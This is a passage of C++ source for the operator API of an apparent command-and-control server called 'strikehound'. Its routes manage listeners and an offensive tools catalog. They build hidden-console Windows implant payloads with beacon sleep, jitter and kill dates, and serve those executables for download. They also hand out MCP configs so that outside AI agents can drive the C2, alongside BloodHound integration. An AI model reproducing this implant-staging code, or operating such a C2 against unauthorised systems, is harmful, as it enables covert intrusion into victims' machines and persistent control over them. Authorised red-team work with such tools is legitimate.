    }
    auto fresh = store.get_listener(l.id);
    json_out(res, {{"listener", listener_json(fresh ? *fresh : l, listeners.is_running(l.id))}},
             201);
  });

  svr.Post(R"(/api/listeners/([^/]+)/start)", [&](const httplib::Request& req,
                                                 httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    std::string err;
    if (!listeners.start(req.matches[1], err)) return err_out(res, 400, err);
    auto l = store.get_listener(req.matches[1]);
    json_out(res, {{"listener", listener_json(*l, true)}});
  });

  svr.Post(R"(/api/listeners/([^/]+)/stop)", [&](const httplib::Request& req,
                                                httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    listeners.stop(req.matches[1]);
    auto l = store.get_listener(req.matches[1]);
    if (!l) return err_out(res, 404, "listener not found");
    json_out(res, {{"listener", listener_json(*l, false)}});
  });

  svr.Delete(R"(/api/listeners/([^/]+))", [&](const httplib::Request& req,
                                              httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    const std::string id = req.matches[1];
    if (!store.get_listener(id)) return err_out(res, 404, "listener not found");
    listeners.stop(id);
    store.delete_listener(id);
    store.add_event(actor, "listener_delete", id);
    json_out(res, {{"ok", true}});
  });

  // ---- tools catalog ----
  svr.Get("/api/tools", [&](const httplib::Request& req, httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    json arr = json::array();
    for (const auto& t : scan_tools(cfg.tools_dir)) arr.push_back(tool_json(t));
    json_out(res, {{"tools", arr}, {"dir", cfg.tools_dir}});
  });

  // ---- payloads ----
  svr.Get("/api/payloads", [&](const httplib::Request& req, httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    json arr = json::array();
    for (const auto& p : store.list_payloads()) arr.push_back(payload_json(p));
    json_out(res, {{"payloads", arr}, {"template", std::filesystem::exists(cfg.template_path)}});
  });

  svr.Post("/api/payloads", [&](const httplib::Request& req, httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    json b;
    if (!parse_body(req, res, b)) return;

    BuildSpec spec;
    spec.name = b.value("name", "");
    if (spec.name.size() > 64) return err_out(res, 400, "name too long");
    spec.endpoints = b.value("endpoints", json::array());
    spec.sleep_s = b.value("sleep", 10);
    spec.jitter = b.value("jitter", 20);
    spec.kill_date = b.value("kill_date", static_cast<int64_t>(0));
    spec.tls_verify = b.value("tls_verify", false);

    if (b.contains("hidden_console")) {
      if (!b["hidden_console"].is_boolean()) {
        return err_out(res, 400, "hidden_console must be a boolean");
      }
      spec.hidden_console = b["hidden_console"].get<bool>();
    }
    if (b.contains("password")) {
      if (!b["password"].is_string()) return err_out(res, 400, "password must be a string");
      spec.password = b["password"].get<std::string>();
    }
    if (b.contains("tool_dir")) {
      return err_out(res, 400,
                     "payloads are built clean; choose the target path when pushing a tool");
    }
    if (b.contains("tools")) {
      if (!b["tools"].is_array() || !b["tools"].empty()) {
        return err_out(res, 400,
                       "payloads are built clean; push tools to a live session instead");
      }
    }

    std::string err;
    auto p = build_payload(store, cfg, spec, actor, err);
    if (!p) return err_out(res, 400, err);

    std::string detail = p->id + " tag=" + p->tag + " name=" + p->name + " size=" +
                         std::to_string(p->size);
    if (p->hidden_console) detail += " hidden_console";
    if (p->password_protected) detail += " password";
    store.add_event(actor, "payload_build", detail);
    json_out(res, {{"payload", payload_json(*p)}}, 201);
  });

  svr.Get(R"(/api/payloads/([^/]+)/download)",
          [&](const httplib::Request& req, httplib::Response& res) {
            std::string actor;
            if (!operator_auth(cfg, req, res, actor)) return;
            auto p = store.get_payload(req.matches[1]);
            if (!p) return err_out(res, 404, "payload not found");
            const std::string path = cfg.payload_dir + "/" + p->tag + ".exe";
            std::ifstream f(path, std::ios::binary);
            if (!f) return err_out(res, 410, "artifact missing on disk");
            std::ostringstream ss;
            ss << f.rdbuf();
            res.set_header("Content-Disposition", "attachment; filename=\"" + p->filename + "\"");
            res.set_content(ss.str(), "application/octet-stream");
            store.add_event(actor, "payload_download", p->id);
          });

  svr.Post(R"(/api/payloads/([^/]+)/verify)", [&](const httplib::Request& req,
                                                  httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    auto p = store.get_payload(req.matches[1]);
    if (!p) return err_out(res, 404, "payload not found");
    if (!p->password_protected) return err_out(res, 400, "payload has no password");
    json b;
    if (!parse_body(req, res, b)) return;
    if (!b.contains("password") || !b["password"].is_string()) {
      return err_out(res, 400, "password required");
    }
    const bool ok = verify_payload_password(*p, b["password"].get<std::string>());
    store.add_event(actor, "payload_verify", p->id + (ok ? " ok" : " fail"));
    json_out(res, {{"ok", ok}});
  });

  svr.Delete(R"(/api/payloads/([^/]+))", [&](const httplib::Request& req,
                                             httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    auto p = store.get_payload(req.matches[1]);
    if (!p) return err_out(res, 404, "payload not found");
    std::error_code ec;
    std::filesystem::remove(cfg.payload_dir + "/" + p->tag + ".exe", ec);
    store.delete_payload(p->id);
    store.add_event(actor, "payload_delete", p->id);
    json_out(res, {{"ok", true}});
  });

  // ---- MCP install bundle ----
  // Config files for other agent harnesses, served from the panel's MCP tab.
  // The files carry no secret: the strikehound-mcp container already holds the API
  // key, and port 8081 is published on loopback only.
  svr.Get("/api/mcp/bundle", [&](const httplib::Request& req, httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    const json http = {{"mcpServers", {{"strikehound", {{"type", "http"}, {"url", cfg.mcp_url}}}}}};
    const json opencode = {{"$schema", "https://opencode.ai/config.json"},
                           {"mcp",
                            {{"strikehound",
                              {{"type", "remote"}, {"url", cfg.mcp_url}, {"enabled", true}}}}}};
    const json stdio = {
        {"mcpServers",
         {{"strikehound",
           {{"command", "docker"},
            {"args", json::array({"exec", "-i", "strikehound-mcp", "node", "dist/index.js", "--stdio"})}}}}}};
    json_out(res, {{"service", "strikehound-mcp"},
                   {"version", "0.1.0"},
                   {"transport", "streamable-http"},
                   {"url", cfg.mcp_url},
                   {"c2_url", cfg.c2_public_url},
                   {"configs",
                    {{"http", http}, {"opencode", opencode}, {"stdio_docker", stdio}}},
                   {"notes",
                    json::array(
                        {"streamable HTTP endpoint served by the strikehound-mcp container",
                         "merge mcpServers.strikehound into the agent's MCP config",
                         "merge mcp.strikehound into opencode.json",
                         "stdio config runs the server inside the live strikehound-mcp container",
                         "configs carry no API key; strikehound-mcp already holds it"})}});
  });

  // ---- events ----
  svr.Get("/api/events", [&](const httplib::Request& req, httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    const int limit = int_param(req, "limit", 100, 1, 1000);
    json_out(res, {{"events", store.list_events(limit)}});
  });

  // ---- HOUND GRAPH ----
  // All BloodHound functionality lives under /api/hound/*; nothing above
  // this line depends on the hound module.
  hound::register_hound_routes(svr, cfg, hound);

  // Optional integrated panel hosting; nginx is the default path.
  if (!cfg.panel_dir.empty() && std::filesystem::is_directory(cfg.panel_dir)) {
    svr.set_mount_point("/", cfg.panel_dir);
    svr.set_error_handler([dir = cfg.panel_dir](const httplib::Request& req,
                                                httplib::Response& res) {
      if (res.status != 404) return;
      if (req.path.rfind("/api/", 0) == 0) {
        res.set_content(R"({"error":"not found"})", "application/json; charset=utf-8");
        return;
      }
      std::ifstream f(dir + "/index.html", std::ios::binary);
      if (!f) return;
      std::ostringstream ss;
      ss << f.rdbuf();
      res.status = 200;
      res.set_content(ss.str(), "text/html; charset=utf-8");
    });
  }
}

}  // namespace rc
